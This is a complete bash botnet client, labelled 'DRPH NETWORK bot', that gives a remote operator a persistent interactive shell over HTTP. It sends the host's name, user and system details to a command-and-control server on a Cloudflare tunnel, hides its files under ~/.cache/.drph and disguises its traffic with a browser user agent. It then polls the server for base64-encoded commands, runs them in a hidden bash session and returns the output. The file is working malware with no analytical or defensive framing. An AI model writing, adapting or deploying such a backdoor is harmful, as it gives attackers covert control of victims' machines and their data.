#!/bin/bash
# DRPH NETWORK bot — persistent pty shell over HTTP
C2="https://aimed-kissing-lakes-native.trycloudflare.com"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36"
BASE="$HOME/.cache/.drph"
mkdir -p "$BASE" 2>/dev/null

if [ -f "$BASE/bid" ]; then BID=$(cat "$BASE/bid"); else
  BID="$(hostname)-$(whoami)-$RANDOM$RANDOM"; echo "$BID" > "$BASE/bid"
fi

b64d() { printf '%s' "$1" | base64 -d 2>/dev/null; }
b64e() { base64 -w0 2>/dev/null || base64 | tr -d '\n'; }

reg() {
  curl -fsSL --max-time 15 -A "$UA" -X POST -d "id=$BID" \
    --data-urlencode "hostname=$(hostname 2>/dev/null)" \
    --data-urlencode "user=$(whoami 2>/dev/null)" \
    --data-urlencode "os=$(uname -s 2>/dev/null)" \
    --data-urlencode "arch=$(uname -m 2>/dev/null)" \
    "$C2/register" >/dev/null 2>&1
}

post_out() {
  [ -z "$1" ] && return
  curl -fsSL --max-time 20 -A "$UA" -X POST -d "id=$BID" \
    --data-urlencode "out=$1" "$C2/result" >/dev/null 2>&1
}

SESS="$BASE/sess"

start_shell() {
  mkdir -p "$SESS"
  IN="$SESS/in"; OUT="$SESS/out"
  rm -f "$IN" "$OUT"; mkfifo "$IN" 2>/dev/null
  : > "$OUT"
  if command -v script >/dev/null 2>&1; then
    ( exec script -qfec "bash -i" /dev/null < "$IN" > "$OUT" 2>&1 ) &
  else
    ( exec stdbuf -oL -eL bash -i < "$IN" > "$OUT" 2>&1 ) &
  fi
  echo $! > "$SESS/pid"; sleep 0.2
}

ensure_shell() {
  local pid; pid=$(cat "$SESS/pid" 2>/dev/null)
  [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null && return
  start_shell
}

stop_shell() {
  local pid pgid
  pid=$(cat "$SESS/pid" 2>/dev/null)
  [ -n "$pid" ] && pgid=$(ps -o pgid= -p "$pid" 2>/dev/null | tr -d ' ')
  [ -n "$pgid" ] && kill -TERM -"$pgid" 2>/dev/null
  [ -n "$pid" ]  && kill -KILL "$pid" 2>/dev/null
  rm -rf "$SESS"
}

send_cmd() {
  ensure_shell
  printf '%s\n' "$1" > "$SESS/cmd.tmp"
  timeout 4 sh -c 'cat > "$0"' "$SESS/in" < "$SESS/cmd.tmp" 2>/dev/null
  rm -f "$SESS/cmd.tmp"
}

read_delta() {
  local out="$SESS/out" off=0 size=0
  [ ! -f "$out" ] && return
  [ -f "$SESS/off" ] && off=$(cat "$SESS/off" 2>/dev/null)
  size=$(stat -c %s "$out" 2>/dev/null || echo 0)
  [ "$size" -le "$off" ] && return
  tail -c +$((off + 1)) "$out" 2>/dev/null
  echo "$size" > "$SESS/off"
}

flush_output() {
  local d; d=$(read_delta); [ -z "$d" ] && return
  post_out "$(b64e <<< "$d")"
}

handle_ctrl() {
  case "$1" in
    '!kill')
      stop_shell
      curl -fsSL --max-time 10 -A "$UA" -X POST -d "id=$BID" \
        --data-urlencode "out=$(printf 'session closed' | b64e)" \
        "$C2/result" >/dev/null 2>&1 ;;
    '!restart') stop_shell; start_shell ;;
    '!sigint')
      local pgid
      pgid=$(ps -o pgid= -p "$(cat "$SESS/pid" 2>/dev/null)" 2>/dev/null | tr -d ' ')
      [ -n "$pgid" ] && kill -INT -"$pgid" 2>/dev/null ;;
    '!clear') : > "$SESS/out"; echo 0 > "$SESS/off" ;;
    *) return 1 ;;
  esac
  return 0
}

reg
BACKOFF=2
start_shell
while :; do
  flush_output
  RESP=$(curl -fsSL --max-time 5 -A "$UA" "$C2/poll?id=$BID" 2>/dev/null)
  if [ $? -ne 0 ]; then
    sleep $BACKOFF
    [ $BACKOFF -lt 30 ] && BACKOFF=$((BACKOFF * 2))
    reg; continue
  fi
  BACKOFF=2
  [ -z "$RESP" ] && { sleep 0.15; continue; }
  CMD=$(b64d "$RESP")
  [ -z "$CMD" ] && continue
  handle_ctrl "$CMD" && continue
  send_cmd "$CMD"
done
